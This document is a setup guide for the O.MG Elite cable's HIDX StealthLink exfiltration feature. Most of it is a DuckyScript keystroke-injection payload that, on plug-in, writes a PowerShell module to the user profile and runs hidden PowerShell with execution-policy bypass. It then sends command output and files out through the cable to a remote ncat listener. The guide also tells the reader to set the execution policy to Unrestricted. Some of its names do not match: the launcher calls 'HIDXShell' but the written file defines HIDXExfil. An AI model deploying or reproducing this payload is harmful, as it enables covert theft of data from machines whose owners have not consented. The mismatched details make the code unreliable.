# HIDX StealthLink - Windows PowerShell Exfil  TCP

- [HIDX StealthLink - Windows PowerShell Exfil  TCP](#hidx-stealthlink---windows-powershell-exfil--tcp)
  - [1. Getting Started](#1-getting-started)
  - [2. Create a Listener](#2-create-a-listener)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
  - [4. Setting up the payload](#4-setting-up-the-payload)
  - [5. Preparing the Host](#5-preparing-the-host)
  - [6. Running the Payload on the Target Machine](#6-running-the-payload-on-the-target-machine)
  - [7. (Optional) If you run into problems](#7-optional-if-you-run-into-problems)
  - [8. Loading Exfil Code](#8-loading-exfil-code)
  - [9. Exfil Data](#9-exfil-data)


## 1. Getting Started
 - Required is an O.MG Elite Device with v.3+ firmware, otherwise these features will not be available. 
 - You *must* have a target host that can listen for the StealthLink connection 
 - The O.MG Elite device must be flashed and configured to run in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device).


## 2. Create a Listener
 - We will be using a Linux Host we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a Linux system is not covered here. 
   - You may use A VPS as well if desired.
   - *The tool can be installed on Windows, but that is not covered here.*
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    For example if we use TCP Port 1234, you can use `iptables` to modify your configuration:
    ```bash
    sudo iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
- Ensure a compatible listener tool is installed. In our example we'll be installing ncat:
- ```bash
  sudo apt update
  sudo apt install -y screen ncat
  ```
- Once installed, it is time to launch it. Start by opening screen by typing the command:
  ```bash
  screen
  ```
- Once screen is launched it will open a new Exfil type the following:
  ```bash
  ncat -kvl 0.0.0.0 1234
  ```
  Note: This instructs the client to listen on all addresses on port TCP 1234
  If successful you should see:
  ```bash
  Ncat: Version 7.94 ( https://nmap.org/ncat )
  Ncat: Listening on 0.0.0.0:1234
  ```
### Information Gathered:

Make sure to copy the IP address of the system! 

## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the  IP of the device Linux system created above.
_Note: You must use a valid IPv4 address and TCP Port which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`

**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Example of configuration section available on Elite Devices:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)

## 4. Setting up the payload


There are multiple ways to deploy or deliver the payload to the target host, described here is taking the script and converting it to DuckyScript3-Style Syntax. . Our proof of concept, written in PowerShell, can be downloaded here [`win-hidexfil.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidexfil.ps1). Other methods such as `Invoke-WebRequest` can be used to download the payload but are not covered here. 

### DuckyScript Ready Payload

```
DUCKY_LANG us
FUNCTION WIN_WRITEFILE()
DELAY 1000
GUI r
DELAY 1000
STRINGLN cmd
DELAY 1000
STRINGLN del %USERPROFILE%\#VAR1
STRINGLN notepad.exe&&exit
DELAY 2000
END_FUNCTION

FUNCTION WIN_SAVEANDSTARTCMD()
DELAY 2000
CTRL s
DELAY 2000
ALT n
DELAY 2000
STRING %USERPROFILE%\#VAR1
DELAY 2000
ENTER
DELAY 1000
GUI r
DELAY 500
STRINGLN powershell -WindowStyle hidden -w hidden -ep bypass -command "ipmo $env:USERPROFILE\HIDXShell.ps1; HIDXShell; sleep"
END_FUNCTION

DELAY 2000
WIN_WRITEFILE(win-hidexfil.ps1)
STRINGLN_BLOCK
<#
HIDXExfil.ps1
Author: Ø1phor1³ (@01p8or13)
Acknowledgements: spiceywasabi, rogandawes
Required Dependencies: Activated HIDX on OMG Elite device
#>

function HIDXExfil {
<#
.DESCRIPTION
A “low and slow” method of covert exfiltration meant to provide alternate 
pentesting pathways beyond using the target host’s network interfaces or 
mass storage.
This POC will allow data exfiltration back to the O.MG’s flash storage or
act as a proxy between the target host and another device, via the O.MG
Device's built-in WiFi interface, which can allow you to receive data via listeners 
like nc, netcat, or similar tools.
This is a POC
X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*


.PARAMETER Message
Message which gets exfiltrated.

.PARAMETER VendorID
Defining vendor ID of the device. (Default: D3C0)

.PARAMETER ProductID
Defining product ID of the device. (Default: D34D)

.EXAMPLE
Defining a message: 
HIDXExfil -Message "hello world"

.EXAMPLE
HIDX usage with every parameter: 
HIDXExfil -VendorID D3C0 -ProductID D34D -Message "test"

.EXAMPLE
Piping output into HIDX: 
whoami | HIDXExfil

.EXAMPLE
Exfiltrating systeminfo with proper formatting:
systeminfo | Out-String | HIDXExfil

.LINK
https://github.com/0iphor13
https://github.com/spiceywasabi
https://github.com/rogandawes

#Credits to Rogan for the idea of filehandle and device identification
#>

    [cmdletbinding()]
    param(
        [Parameter(
            Mandatory = $true,
            ValueFromPipeline = $true)]
            $Message,

        [Parameter(Position = 1)]
            [ValidateNotNullOrEmpty()]
            [String]
            $VendorID = "D3C0", #Default value

        [Parameter(Position = 2)]
            [ValidateNotNullOrEmpty()]
            [String]
            $ProductID = "D34D" # Default value
    )

    $omg = $VendorID + "&PID_" + $ProductID
    function Get-OMGDevice(){
        #Identify OMG device
        $devs = gwmi Win32_USBControllerDevice
        $devicestring=$null
        foreach ($dev in $devs) {
            $wmidev = [wmi]$dev.Dependent
            if ($wmidev.GetPropertyValue('DeviceID') -match ($omg) -and ($null -eq $wmidev.GetPropertyValue('Service'))) {
                $devicestring = ([char]92+[char]92+'?'+[char]92 + $wmidev.GetPropertyValue('DeviceID').ToString().Replace([char]92,[char]35) + [char]35+'{4d1e55b2-f16f-11cf-88cb-001111000030}')
            }
        }

        return $devicestring
    }

    function Send-Message {
        param(
            $fileHandle,
            $payload
        )

        $payloadLength = $payload.Length
        $chunkSize = 8  # Kept at 8 for best experience
        $chunkNr = [Math]::Ceiling($payloadLength / $chunkSize)

 for ($i = 0; $i -lt $chunkNr; $i++) {
        $bytes = New-Object Byte[] (65)
        $start = $i * $chunksize
        $end = [Math]::Min(($i + 1) * $chunksize, $payloadLength)
        $chunkLen = $end - $start
        [System.Buffer]::BlockCopy($payload, $start, $bytes, 1, $chunkLen)
        $filehandle.Write($bytes, 0, 65)
        }
    }

                Add-Type -TypeDefinition @"
using System;
using System.IO;
using Microsoft.Win32.SafeHandles;
using System.Runtime.InteropServices;
namespace omg {
    public class hidx {
        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        public static extern SafeFileHandle CreateFile(String fn, UInt32 da, Int32 sm, IntPtr sa, Int32 cd, uint fa, IntPtr tf);

        public static FileStream open(string fn) {
            return new FileStream(CreateFile(fn, 0XC0000000U, 3, IntPtr.Zero, 3, 0x40000000, IntPtr.Zero), FileAccess.ReadWrite, 3, true);
        }
    }
}
"@
    try {
        $deviceString = Get-OMGDevice

        if ($deviceString -eq $null) {
            Write-Host -ForegroundColor Red "[!]Error: Could not find OMG device - Check VID/PID"
            return
        }

        $fileHandle = [omg.hidx]::open($deviceString)

        if ($fileHandle -eq $null) {
            Write-Host -ForegroundColor Red "[!]Error: Filehandle is empty"
            return
        }

        $payload = [System.Text.Encoding]::ASCII.GetBytes($Message + "`` `n")
        Send-Message -fileHandle $fileHandle -payload $payload

    } catch {
        Write-Host -ForegroundColor Red "[!]Error: $($PSItem.Exception.Message)"
    } finally {
        if ($fileHandle -ne $null) {
            $fileHandle.Close()
        }
    }
}
END_STRINGLN
WIN_SAVEANDSTARTCMD(win-hidexfil.ps1)


```

### Setting up the payload

- Copy the payload from the above section "DuckyScript Ready Payload" into the O.MG Device's Payload tab.
- Click the  `File Menu` in the bottom left of the Payload editor and select from the dropdown `Payload 1`. 
- Click `Save`
- Once saved toggle the `Run This Payload At Boot` toggle to enable it to run when the cable is plugged in. 

## 5. Preparing the Host

- On the target host open up PowerShell as Administrator 
- Run the command `Set-ExecutionPolicy -ExecutionPolicy Unrestricted`
- This will allow any scripts to run on the system. 


## 6. Running the Payload on the Target Machine

- Have the target machine be logged in to an Administrator account (for proof-of-concept purposes)
- Plug the O.MG and wait a few seconds 
- If successful, you should see a monentary flash of windows as the payload saves the contents and runs it. 
- This is only the "first stage", you'll need another stage to be imported and called to perform the exfil.
- This will drop the powershell script in `%USERPROFILE%\win-hidexfil.ps1`

## 7. (Optional) If you run into problems

- If you run into issues at this step go to the O.MG Web Interface and open the `Payload Editor`, from there open the `File Menu`, and load `Payload 1`. 
- Once the payload is loaded, press `Run`. 
- Look for any errors in the O.MG UI. 
- If errors are found consult the troubleshooting document of the HIDX StealthLink documentation. If no errors are found, you may need to consult #omg-support on Discord for more help.

## 8. Loading Exfil Code

- Once the first payload has been dropped, the `HIDXExfil` command must be called to copy contents off the host. To begin open a PowerShell terminal session as an Administrator 
- Import the module (Note: This only needs to be done once per PowerShell Session)
  ```powershell
  Import-Module .\win-hidexfil.ps1
  ```

## 9. Exfil Data

- Call any command and pipe it to `HIDXExfil`
- For example:
  ```powershell
  ifconfig | HIDXExfil
  cat file.txt| HIDXExfil
  ```


